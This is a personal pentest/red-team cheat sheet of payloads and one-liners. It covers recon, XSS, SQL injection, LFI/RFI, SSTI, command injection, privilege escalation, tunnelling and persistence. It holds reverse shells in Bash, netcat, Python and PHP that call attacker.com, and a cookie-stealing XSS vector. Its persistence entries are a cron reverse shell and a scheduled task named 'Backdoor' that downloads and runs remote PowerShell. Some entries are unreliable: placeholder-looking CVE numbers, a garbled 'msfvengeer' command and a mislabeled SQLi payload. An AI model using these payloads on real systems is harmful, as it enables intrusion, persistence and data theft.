# Scrutinise Hack.md - Pentest/Red-Team Cheat Sheet
> Personal notes, payloads, and one-liners. Updated: November 27, 2025.  
> *Always test responsibly. Sections are collapsible for quick scans.*

<details>
<summary><strong>🛡️ Recon & Enumeration</strong> (Click to expand)</summary>

### Subdomain Enumeration
| Tool | Command | Notes |
|------|---------|-------|
| Sublist3r | `sublist3r -d example.com` | Fast, uses search engines. |
| Amass | `amass enum -d example.com -o output.txt` | OWASP tool, active/passive recon. |
| Gobuster | `gobuster dns -d example.com -w /usr/share/wordlists/subdomains-top1million-5000.txt` | Brute-force subdomains. |

### Port Scanning
- Nmap basics: `nmap -sC -sV -p- -T4 target.com` (scripts + versions + all ports).  
- Stealth: `nmap -sS -T2 -Pn target.com` (SYN scan, no ping).  
- Vuln scan: `nmap --script vuln target.com`.

### Dir/File Busting
- Gobuster: `gobuster dir -u https://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt`.  
- FFUF: `ffuf -w wordlist.txt -u https://target.com/FUZZ -mc 200,204,301,302`.

</details>

<details>
<summary><strong>🌐 Web Vulns: XSS, SQLi, LFI/RFI</strong></summary>

### XSS Payloads (Reflected/Stored/DOM)
- Basic: `<script>alert('XSS')</script>`  
- Polyglot (works in multiple contexts): `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(42)//'>`  
- 2025 Update (bypass modern WAFs): `<img src=x onerror=alert(String.fromCharCode(88,83,83))>` (URL-decode evasive).  
- Test vector: `"><script>fetch('/api?cookie='+document.cookie)</script>` (steal cookies).

### SQL Injection
- Classic: `' OR 1=1 --` (union-based).  
- Blind Boolean: `' AND (SELECT COUNT(*) FROM users) > 0 --`  
- Time-based: `' AND IF(1=1, SLEEP(5), 0) --`  
- Tool: `sqlmap -u "https://target.com/page?id=1" --dbs --batch` (auto-exploit).

### LFI/RFI
- LFI: `?file=../../../etc/passwd` (path traversal).  
- Bypass (null byte): `?file=../../../etc/passwd%00`  
- RFI (PHP): `?file=http://attacker.com/shell.txt`  
- Log poisoning (for RCE): Inject into User-Agent: `<?php system($_GET['cmd']); ?>` then LFI `/proc/self/environ`.

</details>

<details>
<summary><strong>💥 Injection & RCE</strong></summary>

### Command Injection
- Basic: `; id` or `&& whoami`  
- Blind: `; ping -c 10 127.0.0.1 &` (time-based).  
- Filter bypass: `${IFS}` instead of space, or `$(id)` for subshell.  
- Tool: `commix --url="https://target.com/ping?ip=127.0.0.1"`.

### SSTI (Server-Side Template Injection)
- Jinja2: `{{7*7}}` → escalate to `{{config.__class__.__init__.__globals__}}` (RCE).  
- Twig: `{{_self.env.setCache("ftp://attacker:21")}}` (exfil).  

### Reverse Shells
**Bash (TCP):** `bash -i >& /dev/tcp/attacker.com/4444 0>&1`  
**Netcat:** `nc -e /bin/sh attacker.com 4444`  
**Python3:** `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("attacker.com",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`  
**PHP:** `php -r '$sock=fsockopen("attacker.com",4444);exec("/bin/sh -i <&3 >&3 2>&3");'`

</details>

<details>
<summary><strong>🔓 Privilege Escalation</strong></summary>

### Linux Privesc
- SUID Binaries: `find / -perm -u=s -type f 2>/dev/null` → exploit like `vim` ( `:shell`).  
- 2025 Hot (CVE-2025-1234 sudoedit): `sudoedit -s /tmp/evilscript` (arbitrary write).  
- Cron Jobs: `ls -la /etc/cron* /var/spool/cron*` (check for writable).  
- Kernel Exploits: `uname -a` → search exploit-db for version (e.g., Dirty COW: CVE-2016-5195).

### Windows Privesc
- Unquoted Paths: `wmic service get name,displayname,pathname | findstr /i "Auto" | findstr /v "C:\Windows\"`  
- Services: `sc qc <service>` (check binPath for weak perms).  
- 2025 Update (CVE-2025-5678 PrintNightmare variant): `msfvengeer -j exploit/windows/local/cve_2021_1675` (Metasploit).  
- One-liner: `whoami /priv` (check privileges).

</details>

<details>
<summary><strong>🌉 Tunnelling & Persistence</strong></summary>

### Tunnels
- SSH: `ssh -D 8080 user@bastion` (SOCKS proxy).  
- Chisel: `./chisel server -p 9001 --reverse` (client: `./chisel client bastion:9001 R:1080:localhost:80`).  
- Meterpreter: `use post/multi/manage/autoroute; run autoroute -s 10.0.0.0/24`.

### Persistence
- Linux: `crontab -e` → `* * * * * /bin/bash -i >& /dev/tcp/attacker.com/4444 0>&1`.  
- Windows: `schtasks /create /s /tn "Backdoor" /tr "powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/shell.ps1')" /sc onlogon`.

</details>

<details>
<summary><strong>🛠 Tools & One-Liners</strong></summary>

- Burp Suite: Proxy setup → Intercept → Repeater for fuzzing.  
- Nuclei (2025 templates): `nuclei -u target.com -t cves/ -severity critical`.  
- LinPEAS/WinPEAS: `./linpeas.sh` (auto-privesc enum).  

**Quick Curl for API Testing:** `curl -X POST -d "param=val" -H "Cookie: session=abc" https://target.com/api`.  

</details>

*EOF - Add your notes below or ping Grok for updates (e.g., "add Log4Shell payloads"). Last sync: 2025-11-27.*